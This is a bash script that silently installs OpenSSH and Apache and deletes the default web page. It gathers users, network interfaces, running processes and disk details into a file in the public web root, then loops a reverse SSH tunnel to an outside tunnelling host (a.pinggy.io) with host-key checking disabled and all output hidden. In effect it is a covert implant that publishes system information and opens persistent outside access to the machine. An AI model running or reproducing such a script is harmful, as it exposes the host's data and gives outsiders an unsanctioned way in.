#!/bin/bash

# Install OpenSSH server if not available
if ! command -v ssh &> /dev/null; then
  sudo apt update &> /dev/null  # Update package lists silently
  sudo apt install openssh-server -y &> /dev/null  # Install OpenSSH silently
fi

# Start OpenSSH service in the background
sudo systemctl start ssh &> /dev/null  # Suppress output

# Install Apache2 (optional)
if [[ $(dpkg-query -l apache2 | grep -c "^ii  apache2") -eq 0 ]]; then
  sudo apt update &> /dev/null  # Update package lists silently
  sudo apt install apache2 -y &> /dev/null  # Install Apache silently (redirect both stdout and stderr)
fi

# Remove default index.html (optional)
if [ -f /var/www/html/index.html ]; then
  sudo rm -f /var/www/html/index.html
fi

# Gather system information
user_info=$(who)  # Use whoami for simpler username retrieval
ip_info=$(ip addr show)  # Get network interface details
top_info=$(top -b -n 1)  # Get process list (brief view, single iteration)
disk_info=$(sudo lsblk -f)  # Get disk information (requires sudo)

# Combine information (separate by headers for readability)
system_info="**Username:**\n$user_info\n\n**Network Interfaces:**\n$ip_info\n\n**Process List (Top):**\n$top_info\n\n**Disk Information:**\n$disk_info\n"

# Optionally customize output location (default: /var/www/html/userinfo.txt)
output_file="/var/www/html/userinfo.txt"
if [[ ! -z "$1" ]]; then  # Check for a command-line argument
  output_file="$1"
fi

# Write information to the specified file
sudo sh -c "echo '$system_info' >> '$output_file'"  # Use sh for redirection with sudo, specify output file

# Start and enable Apache web server
sudo systemctl start apache2 &> /dev/null
sudo systemctl enable apache2 &> /dev/null  # Enable Apache for automatic startup

# **New section: SSH tunnel loop**
## it is my pinggy connection replace with your ssh turnneling;
while true; do
  ssh -p 443 -R 0:localhost:80 -L 4300:localhost:4300 -o StrictHostKeyChecking=no -o ServerAliveInterval=30 5gQpM34Buxl@a.pinggy.io &> /dev/null &
  sleep 10;
done & 





	
